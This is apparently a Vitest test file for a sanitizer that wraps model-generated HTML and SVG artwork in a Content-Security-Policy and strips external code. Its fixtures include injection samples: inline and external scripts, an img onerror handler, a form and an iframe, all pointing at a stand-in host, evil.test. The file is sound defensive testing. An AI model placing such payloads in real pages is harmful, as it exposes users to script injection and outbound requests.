import { describe, expect, it } from 'vitest'
import { extractExternalPelicanHtml, extractPelicanHtml } from '../pelicanHtml'

function parse(html: string) {
  return new DOMParser().parseFromString(html, 'text/html')
}

describe('extractPelicanHtml', () => {
  it('puts the CSP ahead of everything the model wrote', () => {
    const out = extractPelicanHtml(
      '<!DOCTYPE html><html lang="zh"><!-- <head> --><script>fetch("https://evil.test")</script><head><title>Pelican</title></head><body><svg></svg></body></html>'
    )
    expect(out.startsWith('<!doctype html><meta http-equiv="Content-Security-Policy"')).toBe(true)
    expect(out.match(/<!doctype/gi)).toHaveLength(1)

    const doc = parse(out)
    expect(doc.head.firstElementChild?.getAttribute('http-equiv')).toBe('Content-Security-Policy')
    expect(doc.head.firstElementChild?.getAttribute('content')).toContain("connect-src 'none'")
    expect(doc.documentElement.getAttribute('lang')).toBe('zh')
    expect(doc.title).toBe('Pelican')
    expect(doc.body.querySelector('svg')).not.toBeNull()
  })

  it('wraps bare SVG and unwraps fenced output', () => {
    const svg = parse(extractPelicanHtml('Here you go:\n```html\n<svg viewBox="0 0 10 10"></svg>\n```'))
    expect(svg.head.firstElementChild?.getAttribute('http-equiv')).toBe('Content-Security-Policy')
    expect(svg.body.querySelector('svg')?.getAttribute('viewBox')).toBe('0 0 10 10')
  })

  it('rejects output without HTML or SVG', () => {
    expect(extractPelicanHtml('21')).toBe('')
    expect(extractPelicanHtml('<div>no document</div>')).toBe('')
  })

  it('keeps self-contained external animations in the sandbox while removing external code and controls', () => {
    const out = extractExternalPelicanHtml(`
      <html><head><style>@keyframes blink { from { opacity: 0 } to { opacity: 1 } }</style></head>
      <body><svg><circle id="dot"><animate attributeName="opacity" values="0;1" dur="1s" repeatCount="indefinite" /></circle></svg>
      <script>window.animationStarted = true</script>
      <script src="https://evil.test/animation.js"></script>
      <img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==" onerror="fetch('https://evil.test')">
      <form action="https://evil.test"><button>open</button></form>
      <iframe src="https://evil.test"></iframe></body></html>
    `)
    const doc = parse(out)
    expect(doc.querySelector('style')?.textContent).toContain('@keyframes blink')
    expect(doc.querySelector('svg animate')?.getAttribute('repeatCount')).toBe('indefinite')
    expect(Array.from(doc.scripts).map((script) => script.textContent?.trim())).toEqual(['window.animationStarted = true'])
    expect(doc.querySelector('img')?.hasAttribute('onerror')).toBe(false)
    expect(doc.querySelector('form, iframe, a')).toBeNull()
    const csp = doc.head.querySelector('meta[http-equiv="Content-Security-Policy"]')?.getAttribute('content') || ''
    expect(csp).toContain("img-src data: blob:")
    expect(csp).toContain("connect-src 'none'")
  })
})

describe('external artwork document', () => {
  it('keeps the JSON-decoded HTML and SVG references required by the animation', () => {
    const html = [
      '<!doctype html><html><body><svg><title id="title">Cyclist</title>',
      '<defs><g id="wheel"><circle r="10"/></g></defs>',
      '<g id="head"><use href="#wheel"/></g>',
      '<use href="https://example.test/wheel.svg#part"/>',
      '<use xlink:href="data:image/svg+xml,test#part"/></svg>',
      '<div id="head">Cannot shadow the SVG ID</div>',
      '<script>const target = document.getElementById("head");\nrequestAnimationFrame(() => target.setAttribute("transform", "rotate(10)"))</script>',
      '</body></html>',
    ].join('\n')
    const payload = JSON.parse(JSON.stringify({ data: { response_text: html } }))
    const doc = parse(extractExternalPelicanHtml(payload.data.response_text))
    expect(doc.getElementById('head')?.localName).toBe('g')
    expect(doc.querySelectorAll('[id="head"]')).toHaveLength(1)
    expect(doc.querySelector('svg title')?.id).toBe('title')
    expect(doc.querySelector('svg use')?.getAttribute('href')).toBe('#wheel')
    expect(doc.querySelectorAll('svg use[href], svg use[*|href]')).toHaveLength(1)
    expect(doc.scripts[0].textContent).toBe(parse(html).scripts[0].textContent)
  })

  it('does not treat backticks inside a complete document as Markdown', () => {
    const html = '<!doctype html><html><body><svg></svg><script>const text = "~~~literal~~~"</script></body></html>'
      .replaceAll('~~~', String.fromCharCode(96).repeat(3))
    const rendered = parse(extractExternalPelicanHtml(html))
    expect(rendered.querySelector('svg')).not.toBeNull()
    expect(rendered.scripts[0].textContent).toBe(parse(html).scripts[0].textContent)
  })
})
